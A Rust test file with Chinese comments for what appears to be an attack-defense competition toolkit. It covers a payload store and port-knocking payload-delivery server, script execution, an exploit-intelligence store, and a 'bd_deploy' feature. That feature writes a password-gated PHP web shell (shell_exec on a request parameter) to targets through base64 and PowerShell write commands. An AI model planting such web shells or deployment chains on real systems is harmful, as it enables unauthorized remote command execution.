        env.data_dir
            .join("payloads")
            .join("blobs")
            .join(&sha1)
            .is_file(),
        "旧 blob 仍被 rev-shell2 引用——共享 blob 不删"
    );

    // 引用计数：移除 rev-shell（content-two 唯一引用者）→ 新 blob 回收；
    // rev-shell2 引用的 content-one blob 仍在。
    let v = engine.payload_remove("rev-shell").unwrap();
    assert_eq!(v["removed"], true);
    assert_eq!(v["blob_deleted"], true, "content-two 无引用回收");
    // Windows 删除挂起幻影（AV/索引器瞬时句柄）：remove 已 Ok 但名字仍可
    // 枚举是常态——轮询等名字消失，不做即时非存在断言。
    let blob_two = env.data_dir.join("payloads").join("blobs").join(&sha_two);
    let mut gone = !blob_two.exists();
    for _ in 0..40 {
        if gone {
            break;
        }
        std::thread::sleep(Duration::from_millis(50));
        gone = !blob_two.exists();
    }
    assert!(gone, "content-two blob 应已回收: {}", blob_two.display());
    assert!(
        env.data_dir
            .join("payloads")
            .join("blobs")
            .join(&sha1)
            .is_file(),
        "rev-shell2 仍引用 content-one blob——不删"
    );
    let v = engine.payload_remove("rev-shell2").unwrap();
    assert_eq!(v["blob_deleted"], true, "最后引用删除清盘");
    assert_eq!(engine.payload_list().unwrap()["count"], 0);

    // 边界：非法 base64 / 空内容 / 超帽 / 非法 id / 移除缺席。
    let e = engine
        .payload_add("bad", "!not-b64!", None, None, None)
        .unwrap_err();
    assert!(e.contains("base64"), "{e}");
    let e = engine
        .payload_add("empty", "", None, None, None)
        .unwrap_err();
    assert!(e.contains("为空"), "{e}");
    let big = vec![b'x'; crate::model::PAYLOAD_MAX_BYTES + 1];
    let e = engine
        .payload_add("big", &b64(&big), None, None, None)
        .unwrap_err();
    assert!(e.contains("超帽"), "{e}");
    let e = engine
        .payload_add("Bad Id!", &b64(b"x"), None, None, None)
        .unwrap_err();
    assert!(e.contains("payload_id 非法"), "{e}");
    let e = engine.payload_remove("ghost").unwrap_err();
    assert!(e.contains("不存在"), "{e}");
}

#[test]
fn payload_serve_persistence_and_http_pull_e2e() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    let v = engine
        .payload_add("rev-shell", &b64(b"PAYLOAD-BYTES-42"), None, None, None)
        .unwrap();
    let sha = v["sha256"].as_str().unwrap().to_string();

    // 启用（port 0 临时口）→ 同步 tick 出监听。
    engine.payload_serve(true, Some(0)).unwrap();
    let port = tick_listening(&engine);
    let (code, _) = pump_get(&engine, port, &format!("/p/{sha}?t=wrong"));
    assert_eq!(code, 403, "token 错 403");

    // 敲门：token 错 403、对 200 开窗；随后拉取 200 字节精确回传。
    let st = engine.payload_status().unwrap();
    let knock = st["knock_token"].as_str().unwrap().to_string();
    let token = st["token"].as_str().unwrap().to_string();
    let (code, _) = pump_get(&engine, port, &format!("/k/{knock}wrong"));
    assert_eq!(code, 403);
    let (code, body) = pump_get(&engine, port, &format!("/k/{knock}"));
    assert_eq!(code, 200, "敲门 token 对 200");
    assert!(body.starts_with(b"knock accepted"));
    let (code, body) = pump_get(&engine, port, &format!("/p/{sha}?t={token}"));
    assert_eq!(code, 200);
    assert_eq!(body, b"PAYLOAD-BYTES-42", "blob 字节精确回传");
    let (code, _) = pump_get(&engine, port, &format!("/p/{}0?t={token}", &sha[..63]));
    assert_eq!(code, 404, "未知 sha 404");
    let (code, _) = pump_get(
        &engine,
        port,
        &format!("/p/{}?t={token}", sha.to_uppercase()),
    );
    assert_eq!(code, 404, "非小写 hex sha 404");
    let (code, _) = pump_get(&engine, port, "/elsewhere");
    assert_eq!(code, 404);
    // POST 拒（只放行 GET）。
    {
        let knock2 = knock.clone();
        let h = std::thread::spawn(move || {
            use std::io::{Read as _, Write as _};
            let mut s = std::net::TcpStream::connect(("127.0.0.1", port)).unwrap();
            s.set_read_timeout(Some(Duration::from_secs(3))).unwrap();
            write!(
                s,
                "POST /k/{knock2} HTTP/1.1\r\nHost: t\r\nContent-Length: 0\r\n\r\n"
            )
            .unwrap();
            let mut buf = Vec::new();
            let _ = s.read_to_end(&mut buf);
            buf
        });
        let buf = loop {
            engine.payload_server_tick();
            if h.is_finished() {
                break h.join().unwrap();
            }
            std::thread::sleep(Duration::from_millis(20));
        };
        assert!(buf.starts_with(b"HTTP/1.1 405"), "非 GET 405");
    }

    // 事件留痕：knock + pulled（server 转移事件也在）。
    assert!(
        !fired_events(&env, crate::model::event_type::PAYLOAD_KNOCK).is_empty(),
        "敲门事件留痕"
    );
    let pulled = fired_events(&env, crate::model::event_type::PAYLOAD_PULLED);
    assert_eq!(pulled.len(), 1, "拉取事件一次");
    assert_eq!(pulled[0]["payload"]["peer"], "127.0.0.1");
    assert_eq!(pulled[0]["payload"]["sha16"].as_str().unwrap(), &sha[..16]);

    // 状态投影：窗口清单含 127.0.0.1 + 剩余秒。
    let st = engine.payload_status().unwrap();
    assert_eq!(st["windows"][0]["ip"], "127.0.0.1");
    assert!(st["windows"][0]["expires_in_secs"].as_u64().unwrap() > 0);

    // 停登：下个 tick 解绑（serving=false、状态保留）。
    engine.payload_serve(false, None).unwrap();
    engine.payload_server_tick();
    let st = engine.payload_status().unwrap();
    assert_eq!(st["enabled"], false);
    assert_eq!(st["serving"], false);

    // 急停：enabled 状态下 estop → tick 立即解绑；release → tick 复原。
    engine.payload_serve(true, None).unwrap();
    engine.estop.store(true, Ordering::SeqCst);
    engine.payload_server_tick();
    let st = engine.payload_status().unwrap();
    assert_eq!(st["enabled"], true, "estop 只停 accept 状态保持");
    assert_eq!(st["serving"], false);
    engine.estop.store(false, Ordering::SeqCst);
    let port2 = tick_listening(&engine);

    // 重启恢复：新引擎同环境——状态文件 enabled + token 持久，开机即接管。
    let engine2 = engine_at(&env, None, no_estop());
    let port3 = tick_listening(&engine2);
    let st2 = engine2.payload_status().unwrap();
    assert_eq!(st2["token"].as_str().unwrap(), token, "token 持久化不轮换");
    let (code, _) = pump_get(&engine2, port3, &format!("/k/{knock}"));
    assert_eq!(code, 200);
    let (code, body) = pump_get(&engine2, port3, &format!("/p/{sha}?t={token}"));
    assert_eq!(code, 200);
    assert_eq!(body, b"PAYLOAD-BYTES-42");
    let _ = (port, port2);
}

#[test]
fn payload_knock_window_expiry_gate() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    let v = engine
        .payload_add("rev-shell", &b64(b"X"), None, None, None)
        .unwrap();
    let sha = v["sha256"].as_str().unwrap().to_string();
    engine.payload_serve(true, Some(0)).unwrap();
    let port = tick_listening(&engine);
    let st = engine.payload_status().unwrap();
    let knock = st["knock_token"].as_str().unwrap().to_string();
    let token = st["token"].as_str().unwrap().to_string();

    // 敲门 → 手动把窗口拨到过去 → 拉取 403（窗口过期闸）。
    pump_get(&engine, port, &format!("/k/{knock}"));
    let peer: std::net::IpAddr = "127.0.0.1".parse().unwrap();
    engine
        .knock_windows
        .lock()
        .insert(peer, crate::timeutil::now_ms() - 1);
    let (code, _) = pump_get(&engine, port, &format!("/p/{sha}?t={token}"));
    assert_eq!(code, 403, "窗口过期 403");

    // 重敲门重开窗 → 拉取恢复 200。
    let (code, _) = pump_get(&engine, port, &format!("/k/{knock}"));
    assert_eq!(code, 200);
    let (code, _) = pump_get(&engine, port, &format!("/p/{sha}?t={token}"));
    assert_eq!(code, 200, "重敲门重开窗后拉取恢复");
}

#[cfg(windows)]
#[test]
fn script_run_local_execution_and_timeout() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());

    // bat 脚本入库 + script_run（ext=bat——cmd 不挑解释器挑后缀；
    // %~nx0 回显脚本自身文件名——{payload_path} 渲染成实际临时路径的证明）。
    let script = "@echo off\r\necho SCRIPT_OK %~nx0\r\nexit /b 0\r\n";
    engine
        .payload_add(
            "win-echo",
            &b64(script.as_bytes()),
            Some("windows 探测脚本"),
            None,
            None,
        )
        .unwrap();

    // args 带 {payload_path} 占位符 → 渲染成临时脚本路径（cmd /c <路径>
    // 跑通即证明渲染；%~nx0 回显 .bat 文件名佐证）。
    let v = engine
        .script_run(
            "win-echo",
            "cmd",
            Some("/c {payload_path}"),
            Some("bat"),
            None,
        )
        .unwrap();
    assert_eq!(v["code"], 0, "退出码 0: {v}");
    let out = v["output"].as_str().unwrap();
    assert!(out.contains("SCRIPT_OK"), "输出含 marker: {out}");
    assert!(
        out.contains(".bat"),
        "args {{payload_path}} 渲染成临时脚本路径: {out}"
    );
    assert_eq!(v["payload_id"], "win-echo");

    // 缺 {payload_path} → 尾追加兜底（argv = cmd /c <路径>——bat 真实跑通）。
    let v = engine
        .script_run("win-echo", "cmd", Some("/c"), Some("bat"), None)
        .unwrap();
    assert_eq!(v["code"], 0);
    assert!(
        v["output"].as_str().unwrap().contains("SCRIPT_OK"),
        "尾追加兜底应真实执行脚本: {v}"
    );

    // 非零退出 → code 携带 + ok 语义由调用方裁决（本臂诚实回传）。
    engine
        .payload_add(
            "win-fail",
            &b64(b"@echo off\r\nexit /b 3\r\n"),
            None,
            None,
            None,
        )
        .unwrap();
    let v = engine
        .script_run(
            "win-fail",
            "cmd",
            Some("/c {payload_path}"),
            Some("bat"),
            None,
        )
        .unwrap();
    assert_eq!(v["code"], 3, "非零退出码诚实回传");

    // 超时强杀：30s sleep 脚本 + 1s 预算 → Err 含超时字样（总耗时 ~1s）。
    engine
        .payload_add(
            "win-slow",
            &b64(b"@echo off\r\nping -n 30 127.0.0.1 > nul\r\n"),
            None,
            None,
            None,
        )
        .unwrap();
    let e = engine
        .script_run(
            "win-slow",
            "cmd",
            Some("/c {payload_path}"),
            Some("bat"),
            Some(1),
        )
        .unwrap_err();
    assert!(e.contains("超时"), "{e}");

    // 临时文件清理：tmp 目录无残留。
    let tmp = env.data_dir.join("payloads").join("tmp");
    let leftovers: Vec<_> = std::fs::read_dir(&tmp)
        .map(|rd| rd.filter_map(|e| e.ok()).collect())
        .unwrap_or_default();
    assert!(leftovers.is_empty(), "临时文件应清理: {leftovers:?}");

    // 边界：缺席载荷 / 空 interp / 非法 ext。
    let e = engine
        .script_run("ghost", "cmd", None, None, None)
        .unwrap_err();
    assert!(e.contains("载荷不存在"), "{e}");
    let e = engine
        .script_run("win-echo", "  ", None, None, None)
        .unwrap_err();
    assert!(e.contains("interp 为空"), "{e}");
    let e = engine
        .script_run("win-echo", "cmd", None, Some("../evil"), None)
        .unwrap_err();
    assert!(e.contains("ext 非法"), "{e}");

    // estop 冻结拒。
    engine.estop.store(true, Ordering::SeqCst);
    let e = engine
        .script_run("win-echo", "cmd", None, None, None)
        .unwrap_err();
    assert!(e.contains("急停冻结"), "{e}");
}

#[cfg(unix)]
#[test]
fn script_run_local_execution_unix() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    engine
        .payload_add(
            "sh-echo",
            &b64(b"#!/bin/sh\necho UNIX_OK\n"),
            None,
            None,
            None,
        )
        .unwrap();
    let v = engine
        .script_run("sh-echo", "sh", None, Some("sh"), None)
        .unwrap();
    assert_eq!(v["code"], 0);
    assert!(v["output"].as_str().unwrap().contains("UNIX_OK"));
}

#[cfg(windows)]
#[test]
fn pipe_script_step_executes_payload() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    let t = engine.target_add("TeamA", "10.0.0.7").unwrap();
    engine
        .payload_add(
            "win-echo",
            &b64(b"@echo off\r\necho STEP_SCRIPT_OK\r\n"),
            None,
            None,
            None,
        )
        .unwrap();

    // script 步 e2e：expect output_contains 命中 → 终态 done。
    write_pipe(
        &env,
        &serde_json::json!({
            "schema_version": 1, "pipe_id": "p-scripted", "title": "脚本链",
            "risk": "high", "note": "",
            "steps": [{
                "step_id": "sc", "title": "本地脚本", "kind": "script",
                "args": {"payload_id": "win-echo", "interp": "cmd",
                         "args": "/c {payload_path}", "ext": "bat"},
                "expect": {"output_contains": ["STEP_SCRIPT_OK"]}
            }]
        }),
    );
    let v = engine
        .pipe_run(
            "p-scripted",
            std::slice::from_ref(&t.target_id),
            &[],
            None,
            None,
            None,
            &BTreeMap::new(),
            false,
        )
        .unwrap();
    let run_id = v["runs"][0]["run_id"].as_str().unwrap().to_string();
    let r = wait_terminal(&engine, &run_id);
    assert_eq!(r["status"], crate::model::pipe_run_status::DONE, "{r}");
    assert_eq!(r["steps"][0]["ok"], true);
    assert_eq!(r["steps"][0]["expect_ok"], true);
    assert!(
        r["steps"][0]["output"]
            .as_str()
            .unwrap()
            .contains("STEP_SCRIPT_OK")
    );

    // expects_code 对 exit code：echo 成功但断言 code=1 → expect 未命中
    //（on_fail=continue 默认 → run done 但步 expect_ok=false）。
    write_pipe(
        &env,
        &serde_json::json!({
            "schema_version": 1, "pipe_id": "p-scripted2", "title": "脚本链2",
            "risk": "high", "note": "",
            "steps": [{
                "step_id": "sc", "title": "本地脚本", "kind": "script",
                "args": {"payload_id": "win-echo", "interp": "cmd",
                         "args": "/c {payload_path}", "ext": "bat"},
                "expect": {"expects_code": 1}
            }]
        }),
    );
    let v = engine
        .pipe_run(
            "p-scripted2",
            std::slice::from_ref(&t.target_id),
            &[],
            None,
            None,
            None,
            &BTreeMap::new(),
            false,
        )
        .unwrap();
    let run_id = v["runs"][0]["run_id"].as_str().unwrap().to_string();
    let r = wait_terminal(&engine, &run_id);
    assert_eq!(r["steps"][0]["ok"], true, "退出码 0 本身成功");
    assert_eq!(r["steps"][0]["expect_ok"], false, "expects_code=1 未命中");
}

#[test]
fn payload_placeholder_injection_and_fail_loud() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    let t = engine.target_add("TeamA", "10.0.0.7").unwrap();
    let v = engine
        .payload_add("rev-shell", &b64(b"INJECT-CHECK"), None, None, None)
        .unwrap();
    let sha = v["sha256"].as_str().unwrap().to_string();

    // 捕获端点（收 1 连接——request 步直发）。
    let (req_url, req_srv) = spawn_exec_endpoint(1, "PONG".to_string());
    // url 抽出 host:port——占位符模板直打捕获端点，把注入值 {payload_base}/
    // {payload_token} 以 query 回显进捕获请求行（不指向分发服务自身——那会
    // 403 且捕获端点永远等不到连接）。
    let base_part = req_url.trim_start_matches("http://");
    let host = base_part.split('/').next().unwrap().to_string();

    // 服务未启用：前置闸 fail-loud（不半执行）。
    write_pipe(
        &env,
        &serde_json::json!({
            "schema_version": 1, "pipe_id": "p-payload", "title": "分发链",
            "risk": "high", "note": "",
            "steps": [{
                "step_id": "dl", "title": "回显", "kind": "request",
                "args": {"url": format!("http://{host}/gc.php?p={{payload_base}}&t={{payload_token}}&sha={sha}"),
                         "method": "GET"}
            }]
        }),
    );
    let e = engine
        .pipe_run(
            "p-payload",
            std::slice::from_ref(&t.target_id),
            &[],
            None,
            None,
            None,
            &BTreeMap::new(),
            false,
        )
        .unwrap_err();
    assert!(e.contains("载荷分发服务未启用"), "{e}");

    // 启用 + tick → 注入 {payload_base}/{payload_token}；request 步直发捕获
    // 端点，请求行 query 回显注入值——证明注入真实发生（base 是完整 http://
    // URL，token 与 status 投影一致，sha 字面保留）。
    engine.payload_serve(true, Some(0)).unwrap();
    engine.payload_server_tick();
    let st = engine.payload_status().unwrap();
    let token = st["token"].as_str().unwrap().to_string();
    let v = engine
        .pipe_run(
            "p-payload",
            std::slice::from_ref(&t.target_id),
            &[],
            None,
            None,
            None,
            &BTreeMap::new(),
            false,
        )
        .unwrap();
    let run_id = v["runs"][0]["run_id"].as_str().unwrap().to_string();
    let r = wait_terminal(&engine, &run_id);
    assert_eq!(r["status"], crate::model::pipe_run_status::DONE, "{r}");
    assert_eq!(r["steps"][0]["ok"], true, "回显步应成功: {r}");
    let captured = req_srv.join().unwrap();
    assert_eq!(captured.len(), 1);
    assert!(
        captured[0].contains("p=http://"),
        "payload_base 注入为完整 URL: {}",
        captured[0]
    );
    assert!(
        captured[0].contains(&format!("t={token}")),
        "注入 token 与状态一致: {}",
        captured[0]
    );
    assert!(
        captured[0].contains(&format!("sha={sha}")),
        "sha 字面进 url: {}",
        captured[0]
    );

    // 手动停止后发起：前置闸再拦（服务中途停 = 不发新链）。
    engine.payload_serve(false, None).unwrap();
    let e = engine
        .pipe_run(
            "p-payload",
            std::slice::from_ref(&t.target_id),
            &[],
            None,
            None,
            None,
            &BTreeMap::new(),
            false,
        )
        .unwrap_err();
    assert!(e.contains("载荷分发服务未启用"), "{e}");
}

#[test]
fn intel_add_search_match_remove_and_hand_edit_parity() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    let entry = serde_json::json!({
        "intel_id": "i-thinkphp",
        "title": "ThinkPHP RCE 集合",
        "cve": "CVE-2022-46169",
        "fingerprints": ["thinkphp", "tp5-rce"],
        "poc_ref": "pocs/thinkphp",
        "note": "5.x multi-RCE"
    });
    let v = engine.intel_add(mk_intel(&entry)).unwrap();
    assert_eq!(v["replaced"], false);

    // 同 id 幂等覆盖（replaced=true，首登 added_ms 保留）。
    let v = engine.intel_add(mk_intel(&entry)).unwrap();
    assert_eq!(v["replaced"], true);
    assert_eq!(engine.intel_list().unwrap()["count"], 1);

    // 检索：title / cve / fingerprints 子串命中。
    let v = engine.intel_search("think").unwrap();
    assert_eq!(v["count"], 1);
    let v = engine.intel_search("2022-46169").unwrap();
    assert_eq!(v["count"], 1);
    let v = engine.intel_search("MISSING-NOTHING").unwrap();
    assert_eq!(v["count"], 0);

    // 指纹匹配：双向子串（输入 "php-thinkphp-rce" 含 "thinkphp"）。
    let v = engine
        .intel_match(&["php-thinkphp-rce".to_string(), "other".to_string()])
        .unwrap();
    assert_eq!(v["count"], 1);
    assert_eq!(v["items"][0]["hits"], 1);
    assert_eq!(v["items"][0]["matched"][0], "thinkphp");

    // 命中数降序：第二条双指纹命中排在前面。
    let e2 = serde_json::json!({
        "intel_id": "i-double",
        "title": "双指纹",
        "fingerprints": ["thinkphp", "other"]
    });
    engine.intel_add(mk_intel(&e2)).unwrap();
    let v = engine
        .intel_match(&["thinkphp".to_string(), "other".to_string()])
        .unwrap();
    assert_eq!(v["count"], 2);
    assert_eq!(
        v["items"][0]["entry"]["intel_id"], "i-double",
        "双命中降序在前"
    );
    assert_eq!(v["items"][0]["hits"], 2);

    // 校验闸：空 fingerprints 走 validate 拒；缺 title 走反序列化闸
    //（IntelEntry.title 无 default——工具面 from_value 同口径先拒）；
    // 空白 title 过反序列化、走 validate 拒。
    let e = engine
        .intel_add(mk_intel(&serde_json::json!({
            "intel_id": "i-bad", "title": "x", "fingerprints": []
        })))
        .unwrap_err();
    assert!(e.contains("fingerprints"), "{e}");
    let e = serde_json::from_value::<crate::model::IntelEntry>(serde_json::json!({
        "intel_id": "i-bad", "fingerprints": ["fp"]
    }))
    .unwrap_err();
    assert!(e.to_string().contains("title"), "{e}");
    let e = engine
        .intel_add(mk_intel(&serde_json::json!({
            "intel_id": "i-bad", "title": "   ", "fingerprints": ["fp"]
        })))
        .unwrap_err();
    assert!(e.contains("title"), "{e}");

    // 手编同闸：盘上文件塞坏条目 → 下次读诚实拒不缓存坏表；修好自愈。
    let path = env.config_dir.join("intel.json");
    let mut raw = read_json(&path);
    raw["items"][0]["fingerprints"] = serde_json::json!([]);
    std::fs::write(&path, serde_json::to_string_pretty(&raw).unwrap()).unwrap();
    let e = engine.intel_list().unwrap_err();
    assert!(
        e.contains("情报库条目非法") && e.contains("需人工修复"),
        "{e}"
    );
    let mut raw = read_json(&path);
    raw["items"][0]["fingerprints"] = serde_json::json!(["thinkphp"]);
    std::fs::write(&path, serde_json::to_string_pretty(&raw).unwrap()).unwrap();
    assert_eq!(engine.intel_list().unwrap()["count"], 2, "修好自愈");

    // 移除 + 缺席拒。
    let v = engine.intel_remove("i-double").unwrap();
    assert_eq!(v["removed"], true);
    let e = engine.intel_remove("i-double").unwrap_err();
    assert!(e.contains("不存在"), "{e}");
}

// ===========================================================================
// 批次三 E：后门部署面（lang_list / bd_site_eval / bd_deploy）+ 缴获利用候选
// ===========================================================================

/// 语言包清单：缺席注记 / 已部署语言排序 / 模板缺席诚实列 / 散文件不进清单。
#[test]
fn lang_list_absent_deployed_and_template_miss() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());

    // 语言包目录缺席 → count 0 + 诚实注记。
    let v = engine.lang_list().unwrap();
    assert_eq!(v["count"], 0);
    assert!(
        v["notes"][0].as_str().unwrap().contains("语言包目录缺席"),
        "{v}"
    );

    // 部署三语言 + 一个无模板目录 + 一个散文件。
    let root = env.config_dir.join("language");
    let tmpls = [
        (
            "php",
            "<?php if(($_REQUEST['k'] ?? '')!=='{pass}') exit; echo 'GCBDS';",
        ),
        (
            "asp",
            "<% If Request(\"k\") <> \"{pass}\" Then Response.End %>",
        ),
        (
            "aspx",
            "<% if (Request[\"k\"] != \"{pass}\") { Response.End(); } %>",
        ),
    ];
    for (lang, tmpl) in tmpls {
        let d = root.join(lang);
        std::fs::create_dir_all(&d).unwrap();
        std::fs::write(d.join("bd.tmpl"), tmpl).unwrap();
    }
    std::fs::create_dir_all(root.join("nolang")).unwrap();
    std::fs::write(root.join("stray.txt"), "not a language pack").unwrap();

    let v = engine.lang_list().unwrap();
    assert_eq!(v["count"], 4, "三语言 + nolang（散文件不进清单）");
    let items = v["items"].as_array().unwrap();
    let names: Vec<&str> = items.iter().map(|i| i["lang"].as_str().unwrap()).collect();
    assert_eq!(
        names,
        vec!["asp", "aspx", "nolang", "php"],
        "目录名字典序（read_dir 顺序是平台实现细节）"
    );
    assert_eq!(items[0]["has_template"], true);
    assert!(items[0]["template_chars"].as_u64().unwrap() > 0);
    assert_eq!(items[2]["has_template"], false, "nolang 无模板诚实列");
    assert_eq!(items[2]["template_chars"], 0);
}

/// 落点评估：无快照诚实拒 / 机械分类（webroot/可写/临时）/ 排序与深度惩罚 /
/// 显式快照 id / 非候选目录不进清单。
#[test]
fn bd_site_eval_classify_rank_and_no_snapshot() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());

    // 无快照 → 诚实拒不猜。
    let e = engine.bd_site_eval(None).unwrap_err();
    assert!(e.contains("无侦察快照"), "{e}");

    // 布置分类命中目录（www=webroot / www/upload=webroot+可写 / var/tmp/
    // cache=临时）+ 非命中目录 vendor（make_env 自带）。
    let www = env.scan_root.join("www");
    std::fs::create_dir_all(www.join("upload")).unwrap();
    std::fs::create_dir_all(env.scan_root.join("var/tmp/cache")).unwrap();
    std::fs::write(www.join("index.php"), "<?php echo 1; ?>").unwrap();
    std::fs::write(www.join("upload").join("a.php"), "<?php echo 2; ?>").unwrap();
    std::fs::write(
        env.scan_root.join("var/tmp/cache/c.php"),
        "<?php echo 3; ?>",
    )
    .unwrap();

    let snap = engine.recon_run().unwrap();
    let rid = snap["recon_id"].as_str().unwrap().to_string();

    // 显式 id 与缺省（最新）同果。
    let v1 = engine.bd_site_eval(Some(&rid)).unwrap();
    let v2 = engine.bd_site_eval(None).unwrap();
    assert_eq!(v1["recon_id"], v2["recon_id"]);

    // 不存在的 id → 诚实拒。
    let e = engine.bd_site_eval(Some("rec-ghost")).unwrap_err();
    assert!(e.contains("侦察快照不存在"), "{e}");

    let items = v1["items"].as_array().unwrap();
    let paths: Vec<&str> = items.iter().map(|i| i["path"].as_str().unwrap()).collect();
    assert_eq!(
        paths,
        vec!["www", "www/upload", "var/tmp", "var/tmp/cache"],
        "分类分排序：webroot 60 > 临时 30，深度各 -2；vendor 不进候选"
    );
    assert_eq!(items[0]["score"], 58, "60 - (0+1)*2");
    assert_eq!(items[0]["classes"], serde_json::json!(["webroot"]));
    assert_eq!(items[1]["score"], 56, "60 - (1+1)*2");
    assert_eq!(
        items[1]["classes"],
        serde_json::json!(["webroot", "writable"]),
        "两类命中都记（webroot 基分优先）"
    );
    assert_eq!(items[2]["score"], 26, "30 - (1+1)*2");
    assert_eq!(items[3]["score"], 24);
    assert!(v1["total"].as_u64().unwrap() >= 4);
    assert!(
        v1["notes"][0].as_str().unwrap().contains("非已验证可写"),
        "候选定位注记在场"
    );
}

/// bd_deploy e2e：sh 写入（printf base64）+ 读回探活（head base64）全链
/// 过（spawn 端点回显探活期望）；探活未命中诚实注记；cmd 壳命令形态；
/// 参数域/模板占位符/语言包缺席/急停各拒面。
#[test]
fn bd_deploy_e2e_write_probe_and_rejects() {
    use base64::Engine as _;
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    let tmpl = "<?php\nif (($_REQUEST['k'] ?? '') !== '{pass}') { http_response_code(404); exit; }\necho 'GCBDS' . shell_exec($_REQUEST['c'] . ' 2>&1') . 'GCBDE';\n";
    let lang_root = env.config_dir.join("language").join("php");
    std::fs::create_dir_all(&lang_root).unwrap();
    std::fs::write(lang_root.join("bd.tmpl"), tmpl).unwrap();
    let t = engine.target_add("TeamA", "10.0.0.7").unwrap();
    let pass = "gcpass123";
    let rendered = tmpl.replace("{pass}", pass);
    // 探活端点回显 = 前 16 字节单独编码（24 字符含 padding；bd_deploy 比较
    // 前缀取整组对齐的 20 字符——两种编码该段恒一致）。
    let probe_echo = base64::engine::general_purpose::STANDARD.encode(&rendered.as_bytes()[..16]);
    let body = format!("OUT {probe_echo} END");

    // 全链过：写 + 探活双请求（同端点）。
    let (url, srv) = spawn_exec_endpoint(2, body);
    let eid = add_exec_entry(&engine, &t.target_id, &url);
    let v = engine
        .bd_deploy(&eid, "php", "/var/www/html/gc.php", pass, None, None)
        .unwrap();
    assert_eq!(v["probe_ok"], true, "{v}");
    assert_eq!(v["write_code"], 200);
    assert_eq!(v["shell"], "sh");
    assert_eq!(v["pass_chars"], pass.chars().count() as u64);
    assert_eq!(
        v["rendered_chars"],
        rendered.chars().count() as u64,
        "渲染字符数回传"
    );
    assert!(
        v["notes"]
            .as_array()
            .unwrap()
            .iter()
            .any(|n| n.as_str().unwrap().contains("entry_add")),
        "入册指引注记在场"
    );
    let captured = srv.join().unwrap();
    // entry_exec query 落位 percent-encode——空格在捕获请求里是 %20。
    assert!(
        captured[0].contains("printf"),
        "写入命令形态 sh: {}",
        captured[0]
    );
    assert!(captured[0].contains("base64%20-d"));
    assert!(captured[0].contains("gc.php"));
    assert!(
        captured[0].contains("base64") && captured[0].len() > 200,
        "全量 b64 进写入命令"
    );
    assert!(
        captured[1].contains("head%20-c%2016"),
        "探活命令: {}",
        captured[1]
    );
    assert_eq!(v["probe_output"], probe_echo);

    // 探活未命中：端点回显错误内容 → probe_ok false + 诚实注记（不静默）。
    let (url2, srv2) = spawn_exec_endpoint(2, "OUT bm90LXJlYWxsLWJhc2U2NA== END".to_string());
    let eid2 = add_exec_entry(&engine, &t.target_id, &url2);
    let v2 = engine
        .bd_deploy(&eid2, "php", "/var/www/html/gc2.php", pass, None, None)
        .unwrap();
    assert_eq!(v2["probe_ok"], false);
    let notes2: Vec<String> = v2["notes"]
        .as_array()
        .unwrap()
        .iter()
        .map(|n| n.as_str().unwrap().to_string())
        .collect();
    assert!(
        notes2.iter().any(|n| n.contains("读回探活未命中")),
        "{notes2:?}"
    );
    srv2.join().unwrap();

    // cmd 壳命令形态（PowerShell 字节读写）。
    let (url3, srv3) = spawn_exec_endpoint(2, format!("OUT {probe_echo} END"));
    let eid3 = add_exec_entry(&engine, &t.target_id, &url3);
    let v3 = engine
        .bd_deploy(
            &eid3,
            "php",
            "C:\\\\inetpub\\\\gc.php",
            pass,
            Some("cmd"),
            None,
        )
        .unwrap();
    assert_eq!(v3["probe_ok"], true);
    assert_eq!(v3["shell"], "cmd");
    let captured3 = srv3.join().unwrap();
    assert!(captured3[0].contains("powershell"), "{}", captured3[0]);
    assert!(captured3[0].contains("WriteAllBytes"));
    assert!(captured3[1].contains("ToBase64String"));

    // 拒面：未知壳 / 路径带单引号 / 口令过短 / 未知占位符 / 语言包缺席。
    let e = engine
        .bd_deploy(&eid, "php", "/tmp/gc.php", pass, Some("pwsh"), None)
        .unwrap_err();
    assert!(e.contains("未知 shell"), "{e}");
    let e = engine
        .bd_deploy(&eid, "php", "/tmp/it's.php", pass, None, None)
        .unwrap_err();
    assert!(e.contains("单引号"), "{e}");
    let e = engine
        .bd_deploy(&eid, "php", "/tmp/gc.php", "abc", None, None)
        .unwrap_err();
    assert!(e.contains("4..=64"), "{e}");
    let bd_root = env.config_dir.join("language").join("bad");
    std::fs::create_dir_all(&bd_root).unwrap();
    std::fs::write(bd_root.join("bd.tmpl"), "<?php $x = '{pass}' . '{oops}';").unwrap();
    let e = engine
        .bd_deploy(&eid, "bad", "/tmp/gc.php", pass, None, None)
        .unwrap_err();
    assert!(e.contains("未知占位符") && e.contains("oops"), "{e}");
    let e = engine
        .bd_deploy(&eid, "nosuch", "/tmp/gc.php", pass, None, None)
        .unwrap_err();
    assert!(
        e.contains("模板缺席") && e.contains("php"),
        "错误面列已部署语言: {e}"
    );

    // 急停罩：entry_exec 前置 → bd_deploy 诚实拒。
    let estop = std::sync::Arc::new(std::sync::atomic::AtomicBool::new(true));
    let engine_frozen = engine_at(&env, None, estop);
    let e = engine_frozen
        .bd_deploy(&eid, "php", "/tmp/gc.php", pass, None, None)
        .unwrap_err();
    assert!(e.contains("急停"), "{e}");
}

/// BUG-20261216-006：微小模板（渲染 <15 字节）→ 探活期望前缀固定 20 字符
/// 切片越界 panic（&b64[..20] 直切，写入命令已发出后才炸）。修后钳位 =
/// 渲染不足取全量 b64，探活语义不变（目标侧读回 = 全文件 b64）。
#[test]
fn bd_deploy_tiny_template_probe_expect_clamped_no_panic() {
    use base64::Engine as _;
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    let tmpl = "{pass}";
    let lang_root = env.config_dir.join("language").join("tiny");
    std::fs::create_dir_all(&lang_root).unwrap();
    std::fs::write(lang_root.join("bd.tmpl"), tmpl).unwrap();
    let t = engine.target_add("TeamA", "10.0.0.7").unwrap();
    let pass = "gcab"; // 渲染 = "gcab"（4 字节）→ b64 8 字符 < 20
    let rendered = tmpl.replace("{pass}", pass);
    assert!(rendered.len() < 15, "前置：渲染不足 15 字节");
